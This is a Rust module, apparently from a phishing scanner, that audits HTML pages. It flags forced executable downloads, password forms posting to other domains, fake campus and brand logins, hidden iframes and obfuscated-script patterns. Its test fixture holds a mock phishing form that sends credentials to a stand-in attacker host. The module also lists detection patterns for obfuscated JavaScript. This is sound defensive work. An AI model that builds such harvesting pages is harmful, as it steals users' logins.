use crate::analyzers::brand_zh::{extract_effective_domain, BrandRules};
use crate::models::{Category, Evidence, HtmlAudit, Severity};
use scraper::{Html, Selector};
use std::collections::HashSet;
use url::Url;

const DANGEROUS_ATTACHMENT_EXTS: &[&str] = &[
    ".exe", ".msi", ".scr", ".bat", ".cmd", ".ps1", ".apk", ".dmg", ".hta", ".vbs",
];

pub fn analyze_html(
    final_url: &Url,
    content_type: Option<&str>,
    content_disposition: Option<&str>,
    body: &str,
    body_bytes: usize,
    rules: &BrandRules,
    is_official: bool,
) -> (HtmlAudit, Vec<Evidence>) {
    let mut evs = Vec::new();
    let host = final_url
        .host_str()
        .unwrap_or_default()
        .to_ascii_lowercase();
    let page_root = extract_effective_domain(&host).unwrap_or_else(|| host.clone());

    // 1. 检查 Content-Disposition 附件自动下载
    let mut suspicious_download = None;
    if let Some(cd) = content_disposition {
        let cd_lower = cd.to_ascii_lowercase();
        if let Some(ext) = DANGEROUS_ATTACHMENT_EXTS
            .iter()
            .find(|&&e| cd_lower.contains(e))
        {
            suspicious_download = Some(cd.to_string());
            evs.push(Evidence::new(
                Category::HtmlContent,
                Severity::Critical,
                38,
                format!("响应头触发高危可执行文件下载 ({ext})"),
                "服务器通过 Content-Disposition 强制推送可执行程序或移动端安装包，存在极高恶意投递风险。",
                Some(cd.to_string()),
            ));
        }
    }

    let document = Html::parse_document(body);

    // 2. 提取页面 <title>
    let title_sel = Selector::parse("title").expect("valid title selector");
    let title = document
        .select(&title_sel)
        .next()
        .map(|el| {
            el.text()
                .collect::<String>()
                .split_whitespace()
                .collect::<Vec<_>>()
                .join(" ")
        })
        .filter(|t| !t.is_empty());

    // 3. 扫描密码框与表单跨域提交（核心凭据收割特征）
    let form_sel = Selector::parse("form").expect("valid form selector");
    let pwd_sel = Selector::parse("input[type='password'], input[type='PASSWORD']")
        .expect("valid password selector");

    let has_password_input = document.select(&pwd_sel).next().is_some();
    let mut cross_domain_form_actions = Vec::new();

    for form in document.select(&form_sel) {
        let form_has_pwd = form.select(&pwd_sel).next().is_some();
        if !form_has_pwd {
            continue;
        }
        if let Some(action) = form.value().attr("action") {
            let trimmed = action.trim();
            if trimmed.is_empty() || trimmed.starts_with('#') || trimmed.starts_with("javascript:")
            {
                continue;
            }
            if let Ok(target) = final_url.join(trimmed) {
                let target_host = target.host_str().unwrap_or_default().to_ascii_lowercase();
                let target_root =
                    extract_effective_domain(&target_host).unwrap_or_else(|| target_host.clone());
                let is_ip_target = target
                    .host()
                    .is_some_and(|h| matches!(h, url::Host::Ipv4(_) | url::Host::Ipv6(_)));

                if is_ip_target || (!target_root.is_empty() && target_root != page_root) {
                    cross_domain_form_actions.push(target.to_string());
                }
            }
        }
    }

    if !cross_domain_form_actions.is_empty() && !is_official {
        evs.push(Evidence::new(
            Category::HtmlContent,
            Severity::Critical,
            34,
            "检测到密码表单向外部第三方域名提交 (Credential Harvesting)",
            format!(
                "当前页面（根域 `{page_root}`）包含密码输入框，但其表单提交目标指向完全不同的外部主机，属于典型的钓鱼凭据收割手法。"
            ),
            Some(cross_domain_form_actions.join(" | ")),
        ));
    }

    // 4. 页面标题宣称品牌 vs 实际根域名矛盾校验
    let mut claimed_brands = Vec::new();
    if let Some(ref page_title) = title {
        let title_lower = page_title.to_ascii_lowercase();

        // 4a. 检查校园统一身份认证页面伪装
        if !rules.is_official_campus_domain(&host) {
            for kw in &rules.campus_auth.title_keywords {
                if page_title.contains(kw.as_str()) {
                    claimed_brands.push(format!("高校门户({kw})"));
                    if has_password_input {
                        evs.push(Evidence::new(
                            Category::HtmlContent,
                            Severity::Critical,
                            36,
                            "伪造高校统一身份认证登录页",
                            format!(
                                "页面标题宣称「{page_title}」且含密码输入框，但实际承载域名 `{page_root}` 并非 `.edu.cn` 官方教育域名。"
                            ),
                            Some(format!("title={page_title}, host={host}")),
                        ));
                    } else {
                        evs.push(Evidence::new(
                            Category::HtmlContent,
                            Severity::Medium,
                            18,
                            "非教育域页面标题包含校园认证宣称",
                            format!("页面标题包含 `{kw}`，但域名 `{page_root}` 不属于 `.edu.cn` 官方教育网。"),
                            Some(page_title.clone()),
                        ));
                    }
                    break;
                }
            }
        }

        // 4b. 检查主流品牌宣称矛盾
        let mut seen_brand = HashSet::new();
        for brand in &rules.brands {
            let is_this_brand_official = brand
                .official_domains
                .iter()
                .any(|d| host == *d || host.ends_with(&format!(".{d}")));
            if is_this_brand_official {
                continue;
            }
            let hit_title = brand
                .title_keywords
                .iter()
                .any(|kw| title_lower.contains(&kw.to_ascii_lowercase()));
            if hit_title && seen_brand.insert(brand.name.clone()) {
                claimed_brands.push(brand.name.clone());
                let score = if has_password_input { 32 } else { 18 };
                evs.push(Evidence::new(
                    Category::HtmlContent,
                    if has_password_input {
                        Severity::Critical
                    } else {
                        Severity::Medium
                    },
                    score,
                    format!("页面标题宣称「{}」，但域名不属于该品牌官方", brand.name),
                    if has_password_input {
                        format!(
                            "页面标题出现「{}」并部署了密码输入框，但实际域名 `{page_root}` 非官方白名单，高度疑似高仿登录钓鱼页。",
                            brand.name
                        )
                    } else {
                        format!(
                            "页面标题提及「{}」，但承载域 `{page_root}` 不在官方域名列表中，建议核实真实身份。",
                            brand.name
                        )
                    },
                    Some(format!("title={page_title}")),
                ));
            }
        }
    }

    // 5. 隐藏 iframe 嗅探
    let iframe_sel = Selector::parse("iframe").expect("valid iframe selector");
    let mut hidden_iframes = 0usize;
    for iframe in document.select(&iframe_sel) {
        let style = iframe
            .value()
            .attr("style")
            .unwrap_or_default()
            .to_ascii_lowercase();
        let width = iframe.value().attr("width").unwrap_or_default();
        let height = iframe.value().attr("height").unwrap_or_default();
        let src = iframe
            .value()
            .attr("src")
            .unwrap_or_default()
            .to_ascii_lowercase();
        if style.contains("display:none")
            || style.contains("display: none")
            || style.contains("opacity:0")
            || width == "0"
            || height == "0"
            || src.starts_with("data:text/html")
        {
            hidden_iframes += 1;
        }
    }
    if hidden_iframes > 0 && !is_official {
        evs.push(Evidence::new(
            Category::HtmlContent,
            Severity::Medium,
            14,
            format!("检测到 {hidden_iframes} 个隐蔽 iframe 嵌套"),
            "页面存在 0 像素、不可见或 data URI 形式的 iframe，常见于静默挂马或点击劫持。",
            None,
        ));
    }

    // 6. 静态脚本混淆特征检测
    let body_lower = body.to_ascii_lowercase();
    let mut obfuscated_js_hits = Vec::new();
    for (needle, label) in [
        ("eval(atob(", "eval(atob(...)) Base64 动态解码执行"),
        (
            "document.write(unescape(",
            "document.write(unescape(...)) 逃逸注入",
        ),
        ("eval(function(p,a,c,k,e,", "Packer 压缩混淆恶意脚本模式"),
        ("fromcharcode", "大量 String.fromCharCode 字符拼装混淆"),
    ] {
        if body_lower.contains(needle) {
            if needle == "fromcharcode" && body_lower.matches("fromcharcode").count() < 3 {
                continue;
            }
            obfuscated_js_hits.push(label.to_string());
        }
    }
    if !obfuscated_js_hits.is_empty() && !is_official {
        evs.push(Evidence::new(
            Category::HtmlContent,
            Severity::Medium,
            16,
            "页面包含可疑脚本混淆特征",
            format!("静态扫描命中: {}", obfuscated_js_hits.join("；")),
            None,
        ));
    }

    let audit = HtmlAudit {
        fetched: true,
        content_type: content_type.map(ToString::to_string),
        title,
        body_bytes,
        has_password_input,
        cross_domain_form_actions,
        hidden_iframes,
        suspicious_download,
        obfuscated_js_hits,
        claimed_brands,
    };

    (audit, evs)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn catches_cross_domain_credential_harvesting() {
        let rules = BrandRules::builtin();
        let url = Url::parse("https://login-ncepu.verify-cn.top/login").unwrap();
        let html = r#"
            <html><head><title>统一身份认证 - 校园网登录</title></head>
            <body>
                <form action="https://steal-creds.evil-collector.xyz/collect" method="post">
                    <input type="text" name="user">
                    <input type="password" name="pass">
                </form>
            </body></html>
        "#;
        let (audit, evs) = analyze_html(
            &url,
            Some("text/html"),
            None,
            html,
            html.len(),
            &rules,
            false,
        );
        assert!(audit.has_password_input);
        assert_eq!(audit.cross_domain_form_actions.len(), 1);
        assert!(evs.iter().any(|e| e.title.contains("第三方域名提交")));
        assert!(evs.iter().any(|e| e.title.contains("伪造高校统一身份认证")));
    }
}
